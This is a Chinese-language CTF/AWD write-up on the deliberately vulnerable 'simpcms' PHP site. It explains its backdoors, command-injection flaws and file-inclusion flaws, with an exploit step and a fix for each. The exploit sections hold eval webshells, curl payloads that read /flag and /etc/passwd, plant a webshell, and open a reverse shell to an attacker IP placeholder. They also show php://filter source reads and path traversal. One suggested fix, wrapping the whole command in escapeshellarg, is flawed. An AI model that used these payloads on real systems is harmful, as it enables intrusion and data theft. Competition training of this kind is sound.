# simpcms漏洞讲解

## 一、自带后门

### 漏洞一：`a.php` 隐藏一句话木马

**漏洞位置**：`/var/www/html/a.php`

/var/www/html/shell1.php

**具体代码**：

```
<?php @eval($_POST['cmd']);?>
```

**代码解析**：

- `<?php ... ?>`：PHP代码标记，告诉服务器这是需要执行的PHP脚本。

- `$_POST['cmd']`：接收POST请求中名为`cmd`的参数值。`$_POST`是PHP的超全局数组，专门存放POST数据。

- `eval()`：将字符串作为PHP代码执行。这是整个后门的核心，它把攻击者传入的任意字符串变成了可执行的服务器端命令。

- `@`：错误抑制符，隐藏执行错误，避免暴露攻击行为。

**文件名分析**：

文件名以`.`开头，在Linux系统中是隐藏文件。普通`ls`命令看不到，必须用`ls -la`才能显示。这个特性让后门更加隐蔽，防守方日常巡检容易遗漏。

**利用方式**：

用蚁剑或curl直接连接，密码为`cmd`。

```
curl -X POST http://靶机地址/.a.php -d "cmd=system('cat /flag');"
```

### 漏洞二：`config.php` 中的后门

**漏洞位置**：`/var/www/html/config.php`

**具体代码**：

```
@eval($_REQUEST['x']);
```

**代码解析**：

- `$_REQUEST['x']`：`$_REQUEST`合并了GET、POST和COOKIE三种输入源。攻击者可通过URL参数、表单提交或Cookie传递恶意代码，利用方式更灵活。

- `eval()`：与前一个后门相同，执行传入的代码。

- `@`：抑制错误。

**为什么放在配置文件中**：

`config.php`通常被所有页面通过`include`加载。后门放在这里，意味着攻击者访问网站的任何页面时，只要带上`x`参数，都能触发后门。不需要专门访问某个特定文件。

**利用方式**：

```
# GET方式
curl "http://靶机地址/?x=system('cat /flag');"

# POST方式
curl -X POST http://靶机地址/index.php -d "x=system('cat /flag');"

# Cookie方式
curl -b "x=system('cat /flag');" http://靶机地址/
```

### 漏洞三：`index.php` 中的后门

**漏洞位置**：`/var/www/html/index.php`

**具体代码**：

```
@eval($_REQUEST['x']);
```

**代码解析**：

与`config.php`中的后门完全一致，同样使用`$_REQUEST`接收参数，同样使用`eval`执行代码。

**为什么放在入口文件中**：

`index.php`是网站入口，每次请求都会经过它。后门放在这里意味着每一次对网站任何页面的请求，都会执行这行后门代码。对于攻击者来说，这是触发频率最高、覆盖面最广的位置。

**加固方案**：

找到这些包含`eval($_REQUEST`或`eval($_POST`的代码行，**直接删除**。比赛开始后立即执行以下命令定位后门：

```
grep -rn "eval(" /var/www/html/ --include="*.php"
grep -rn "\$_REQUEST" /var/www/html/ --include="*.php"
```

## 二、命令执行

### 漏洞一：`footer.php` 命令执行

**漏洞位置**：`/var/www/html/footer.php` 和 `/var/www/html/admin/footer.php`

**具体代码**：

```
$shell=@$_POST['shell'];
@system($shell);
if($shell !=""){
    exit();
}
```

**代码解析**：

第一行`$shell=@$_POST['shell'];`接收用户通过POST方式提交的数据，参数名为`shell`。`@`符号用于抑制可能出现的错误信息。`$_POST`是PHP的超全局数组，专门存放POST请求体中传递的参数。

第二行`@system($shell);`是整个漏洞的核心。`system()`是PHP内置函数，用于执行系统命令并直接输出执行结果。`@`符号抑制命令执行过程中可能产生的错误。`$shell`的值直接来自用户输入，没有任何过滤或转义。Shell环境下有一些特殊字符可以用来分隔多条命令：分号`;`表示无论前一条命令是否成功都继续执行下一条；管道符`|`将前一个命令的输出传给后一个命令；与号`&&`表示前一条命令成功后才执行后一条；或号`||`表示前一条命令失败后才执行后一条。攻击者可以利用这些字符在正常命令后追加执行自己的命令。

第三行开始的`if($shell !=""){ exit(); }`是一个条件判断：如果`$shell`不为空，就终止脚本。但是这段代码的逻辑存在致命问题——`system($shell)`在`exit()`之前执行。也就是说，**命令先被执行了，脚本才退出**。这个判断完全没有起到任何防护作用。攻击者传入的命令已经执行完毕，产生的影响已经发生，后面的`exit()`只是让页面不继续输出后续的HTML内容而已。

这个漏洞的危险性还在于它的触发方式非常隐蔽。攻击者通过POST方式传递`shell`参数，参数不会显示在URL中。普通的管理员在查看服务器日志时，如果不仔细分析POST请求体，很难发现攻击行为。

**利用方式**：

```
# 测试漏洞是否存在
curl -X POST http://靶机地址/footer.php -d "shell=whoami"

# 读取flag文件
curl -X POST http://靶机地址/footer.php -d "shell=;cat /flag"

# 写入一句话木马到网站根目录
curl -X POST http://靶机地址/footer.php -d "shell=;echo '<?php @eval(\$_POST[x]);?>' > /var/www/html/shell.php"

# 反弹Shell到攻击机
curl -X POST http://靶机地址/footer.php -d "shell=;bash -c 'bash -i >& /dev/tcp/攻击者IP/端口 0>&1'"

# 使用管道符的另一种写法
curl -X POST http://靶机地址/footer.php -d "shell=|cat /flag"

# 使用&&的写法
curl -X POST http://靶机地址/footer.php -d "shell=&&cat /flag&&echo"
```

**加固方案**：

修复前的代码是：

```
$shell=@$_POST['shell'];
@system($shell);
if($shell !=""){
    exit();
}
```

修复后有两种方案。方案一最为彻底：如果业务不需要这个功能，直接删除整个`system($shell)`语句。在AWD比赛中，这通常是最快、最安全的选择。方案二：如果必须保留命令执行功能，需要对用户输入进行严格过滤。可以使用`escapeshellarg()`函数对参数进行转义，这个函数会给字符串加上单引号包裹，并对字符串内部的单引号进行转义，确保整个输入被当作一个安全的、不可分割的参数，Shell不会解析其中的特殊字符。

```
// 修复后方案一：删除危险代码
// 直接删除 system($shell) 这一行

// 修复后方案二：使用 escapeshellarg() 转义
$shell = @$_POST['shell'];
if (!empty($shell)) {
    system(escapeshellarg($shell));
}
```

另外，还可以在`php.ini`中设置`disable_functions = system,exec,passthru,shell_exec`，从PHP层面禁用这些危险函数，作为纵深防御的一环。

  

### 漏洞二：`admin/header.php` 命令执行

**漏洞位置**：`/var/www/html/admin/header.php`

**具体代码**：

```
exec($p);
```

**代码解析**：

`exec()`与`system()`功能相似，都是执行系统命令。区别在于`exec()`不会直接输出命令执行的结果，而是将输出保存到第二个参数（如果提供的话）中，并且只返回最后一行。这使得利用`exec()`的漏洞在页面回显上不如`system()`直观，但攻击者仍然可以通过将命令输出重定向到文件、或者使用curl将数据外带等方式获取执行结果。

`$p`变量来自用户输入，同样没有经过任何过滤。攻击者可以通过GET或POST方式控制这个变量的值，注入任意系统命令。这个漏洞位于`admin`目录下，通常后台管理功能需要登录才能访问，但如果攻击者通过SQL注入万能密码等方式绕过了登录验证，就能直接利用这个漏洞。

**利用方式**：

```
# 测试漏洞（如果页面没有直接输出，可以用echo测试）
curl "http://靶机地址/admin/header.php?p=whoami"

# 读取flag（输出可能不会直接显示，可以写入文件再读取）
curl "http://靶机地址/admin/header.php?p=;cat /flag > /var/www/html/flag.txt"
curl "http://靶机地址/flag.txt"

# 反弹Shell
curl "http://靶机地址/admin/header.php?p=;bash -c 'bash -i >& /dev/tcp/攻击者IP/端口 0>&1'"
```

  

**加固方案**：

修复前的代码是`exec($p);`。修复后的方案与`footer.php`类似。可以使用白名单限制可执行的命令，只允许预先定义好的安全命令。修复后的代码为：

```
$allowed = ['date', 'uptime', 'whoami'];
if (in_array($p, $allowed)) {
    exec($p);
} else {
    die('命令不允许');
}
```

也可以使用`escapeshellarg()`进行转义：`exec(escapeshellarg($p));`。同样建议在`php.ini`中禁用危险函数。

## 三、文件包含

### 漏洞一：`about.php` 任意文件包含

**漏洞位置**：`/var/www/html/about.php`

**具体代码**：

```
include($file);
```

**代码解析**：

`include()`是PHP中用来引入文件的函数。它会将指定文件的内容插入到当前页面中。如果引入的文件是PHP脚本，其中的代码会被执行；如果是文本文件或图片，内容会被直接输出到页面上。`include()`与`require()`的区别在于：当文件不存在时，`include()`只会产生一个警告，脚本继续运行；而`require()`会产生致命错误，脚本终止。从攻击的角度看，这两者都可以被利用来包含恶意文件。

`$file`这个变量直接来自`$_GET['file']`，完全由用户通过URL参数控制。代码中没有对`$file`的值进行任何过滤或限制。攻击者可以传入任意文件路径，实现两方面的攻击：第一，读取服务器上的任意文件，如系统密码文件、网站配置文件（包含数据库密码）、日志文件等；第二，结合文件上传功能，先上传一个包含PHP代码的图片文件（图片马），然后通过这个包含漏洞去加载图片马，图片中的PHP代码就会被执行。

**利用方式**：

```
# 读取系统密码文件
curl "http://靶机地址/about.php?file=/etc/passwd"

# 读取网站配置文件（可能包含数据库账号密码）
curl "http://靶机地址/about.php?file=config.php"
# 注意：直接访问config.php会被PHP解析，可能看不到源码。可以使用php://filter进行Base64编码读取
curl "http://靶机地址/about.php?file=php://filter/convert.base64-encode/resource=config.php"

# 使用路径穿越读取上级目录的文件
curl "http://靶机地址/about.php?file=../../../../etc/hosts"

# 结合文件上传执行代码
# 第一步：上传一个图片马（包含 <?php @eval($_POST['x']);?> 的jpg文件）
# 第二步：通过文件包含加载这个图片马
curl "http://靶机地址/about.php?file=uploads/webshell.jpg"
# 第三步：使用蚁剑连接 about.php，密码 x，因为包含的图片马代码在about.php上下文中执行
```

**加固方案**：

修复前的代码是`include($file);`，直接使用用户输入作为文件路径。修复后应该使用白名单限制可包含的文件。具体代码为：

```
$allowed_pages = ['about', 'contact', 'help'];
$page = $_GET['file'] ?? 'about';
if (in_array($page, $allowed_pages)) {
    include($page . '.php');
} else {
    die('页面不存在');
}
```

这样，无论攻击者传入什么路径，都会被限制在预定义的白名单中。不在白名单中的请求会被直接拒绝。另外，也可以使用`basename()`函数去除用户输入中的目录部分，只保留文件名，然后将文件限制在特定目录下：`$file = basename($_GET['file']); include('pages/' . $file);`。在`php.ini`中设置`allow_url_include = Off`可以禁止包含远程URL，防止远程文件包含漏洞。

---

### 漏洞二：`contact.php` 任意文件包含

**漏洞位置**：`/var/www/html/contact.php`

**具体代码**：

```
include($path);
```

**代码解析**：

这个漏洞与`about.php`完全一致，只是变量名从`$file`变成了`$path`。`$path`来自`$_GET['path']`，用户可以控制这个参数的值。代码中同样没有任何过滤或限制，攻击者可以传入任意文件路径。

**利用方式**：

与`about.php`相同，可以通过控制`path`参数读取任意文件或包含上传的图片马。

```
# 读取系统文件
curl "http://靶机地址/contact.php?path=/etc/passwd"

# 包含图片马执行代码
curl "http://靶机地址/contact.php?path=uploads/shell.jpg"

# Base64编码读取PHP源码
curl "http://靶机地址/contact.php?path=php://filter/convert.base64-encode/resource=config.php"
```

**加固方案**：

修复前的代码是`include($path);`。修复方案与`about.php`相同，使用白名单或`basename()`进行路径净化。

```
$allowed_pages = ['about', 'contact', 'help'];
$page = $_GET['path'] ?? 'contact';
if (in_array($page, $allowed_pages)) {
    include($page . '.php');
} else {
    die('页面不存在');
}
```
